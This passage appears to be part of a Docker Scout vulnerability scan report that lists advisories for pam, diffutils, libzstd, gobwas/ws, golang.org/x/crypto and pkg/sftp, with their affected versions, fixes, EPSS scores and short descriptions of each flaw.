A flaw was found in pam. When built with libeconf and an unconfigured vendor directory, the pam_econf configuration handler misinterprets the search path, causing it to look for configuration files in a relative directory within the current working directory. A local attacker can exploit this by placing crafted environment configuration files in a world-writable location. If an administrator executes a privileged command from that directory, the malicious variables are loaded into the privileged process, resulting in local privilege escalation.

---
- pam <unfixed> (unimportant)
https://bugzilla.redhat.com/show_bug.cgi?id=2585412
https://github.com/linux-pam/linux-pam/pull/1070
Debian does not build with libeconf runtime support

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 1" src="https://img.shields.io/badge/L-1-fce1a9"/> <!-- unspecified: 0 --><strong>diffutils</strong> <code>1:3.10-4</code> (deb)</summary>

<small><code>pkg:deb/debian/diffutils@1%3A3.10-4?arch=amd64&distro=debian-13.8</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-53910?s=debian&n=diffutils&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2026--53910" src="https://img.shields.io/badge/CVE--2026--53910-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.291%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>23rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

diff3 tool from GNU diffutils is vulnerable to a heap‑based buffer overflow due to multiple signed integer overflows in line‑mapping calculations. Incorrect arithmetic in mapping line ranges can result in corrupted values being used for memory allocation and loop bounds. When processing crafted diff output, these overflows may cause the application to allocate insufficient memory and subsequently perform out‑of‑bounds writes during internal processing.  An attacker who can control the output of the diff program used by diff3 (e.g. via --diff-program pointing to a malicious script) can trigger out-of-bounds writes, resulting in a crash and potentially remote code execution depending on the environment.   This issue has been fixed in commit 9ff04d5b84743e331e80b589335a52c5480d1815   NOTE: The project maintainers claim that this is not a security issue. They state that the worst outcome this issue can cause is a crash of diff and that it cannot be used to escalate privileges.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 1" src="https://img.shields.io/badge/L-1-fce1a9"/> <!-- unspecified: 0 --><strong>libzstd1</strong> <code>1.5.7+dfsg-1</code> (deb)</summary>

<small><code>pkg:deb/debian/libzstd1@1.5.7%2Bdfsg-1?arch=amd64&distro=debian-13.8&upstream=libzstd</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-124851?s=debian&n=libzstd&ns=debian&t=deb&osn=debian&osv=13&vr=%3C1.5.7%2Bdfsg-1%2Bdeb13u1"><img alt="low : CVE--2026--124851" src="https://img.shields.io/badge/CVE--2026--124851-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.5.7+dfsg-1+deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>1.5.7+dfsg-1+deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.685%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>54th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

An information disclosure vulnerability in Zstandard versions 1.5.1 through 1.5.7 allows specially crafted compressed data to expose the contents of an internal buffer through decompressed output. The buffer is 64 KiB in the default configuration and may contain uninitialized memory or literals from earlier decompressions performed using the same decompression context. An attacker who can submit compressed data and observe the resulting output can recover the buffer's contents.

---
[experimental] - libzstd 1.6.0+dfsg-0.1
- libzstd 1.6.0+dfsg-0.4 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1155105)
https://www.facebook.com/security/advisories/cve-2026-124851
Fixed by: https://github.com/meta/zstd/commit/0c9d297531a9f15a717ff24604afc0843b3b1427 (v1.6.0)

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 2" src="https://img.shields.io/badge/U-2-lightgrey"/><strong>github.com/gobwas/ws</strong> <code>1.4.0</code> (golang)</summary>

<small><code>pkg:golang/github.com/gobwas/ws@1.4.0</code></small><br/>
<a href="https://scout.docker.com/v/GHSA-w3c3-gp3p-3wxm?s=golang&n=ws&ns=github.com%2Fgobwas&t=golang&vr=%3E%3D1.1.0%2C%3C1.6.0"><img alt="unspecified : GHSA--w3c3--gp3p--3wxm" src="https://img.shields.io/badge/GHSA--w3c3--gp3p--3wxm-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.1.0<br/><1.6.0</code></td></tr>
<tr><td>Fixed version</td><td><code>1.6.0</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

The wsflate package decompresses permessage-deflate WebSocket payloads without a configurable limit on the inflated output size. Wire-level frame and message limits apply only to compressed bytes, allowing a peer that negotiates permessage-deflate compression to amplify memory allocation by up to ~1000x per message and cause denial of service.

</blockquote>
</details>

<a href="https://scout.docker.com/v/GHSA-4xr6-hc3h-f6jq?s=golang&n=ws&ns=github.com%2Fgobwas&t=golang&vr=%3C1.5.0"><img alt="unspecified : GHSA--4xr6--hc3h--f6jq" src="https://img.shields.io/badge/GHSA--4xr6--hc3h--f6jq-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.5.0</code></td></tr>
<tr><td>Fixed version</td><td><code>1.5.0</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

ws.ReadFrame, ws.MustReadFrame, and the wsutil message readers allocate a buffer of the payload length declared in the frame header before reading any payload bytes. A remote unauthenticated peer can send a frame header declaring a large payload length and cause an out-of-memory crash.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 1" src="https://img.shields.io/badge/U-1-lightgrey"/><strong>golang.org/x/crypto</strong> <code>0.58.0</code> (golang)</summary>

<small><code>pkg:golang/golang.org/x/crypto@0.58.0</code></small><br/>
<a href="https://scout.docker.com/v/GO-2026-5932?s=golang&n=crypto&ns=golang.org%2Fx&t=golang&vr=%3C0.58.1-0.20261009181718-2f1f834330b2"><img alt="unspecified : GO--2026--5932" src="https://img.shields.io/badge/GO--2026--5932-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;0.58.1-0.20261009181718-2f1f834330b2</code></td></tr>
<tr><td>Fixed version</td><td><code>0.58.1-0.20261009181718-2f1f834330b2</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

The golang.org/x/crypto/openpgp package is unsafe by design, has numerous known security issues, is not maintained, and should not be used.

If you are required to interoperate with OpenPGP systems and need a maintained package, consider github.com/ProtonMail/go-crypto/openpgp which is a maintained fork that aims to be a drop-in replacement for this package.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 1" src="https://img.shields.io/badge/U-1-lightgrey"/><strong>github.com/pkg/sftp</strong> <code>1.13.9</code> (golang)</summary>

<small><code>pkg:golang/github.com/pkg/sftp@1.13.9</code></small><br/>
<a href="https://scout.docker.com/v/GHSA-2cq8-f6vp-3rjq?s=golang&n=sftp&ns=github.com%2Fpkg&t=golang&vr=%3C1.13.13"><img alt="unspecified : GHSA--2cq8--f6vp--3rjq" src="https://img.shields.io/badge/GHSA--2cq8--f6vp--3rjq-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.13.13</code></td></tr>
<tr><td>Fixed version</td><td><code>1.13.13</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

RequestServer registers a new handle in openRequests before Request.open or Request.opendir initializes Request.Method. An authenticated client that pipelines an OPEN or OPENDIR request followed by a READ or WRITE on the next sequential handle can trigger a data race on Request.Method, leading to a nil-pointer dereference panic that terminates the server process.

</blockquote>
</details>
</details></td></tr>
</table>

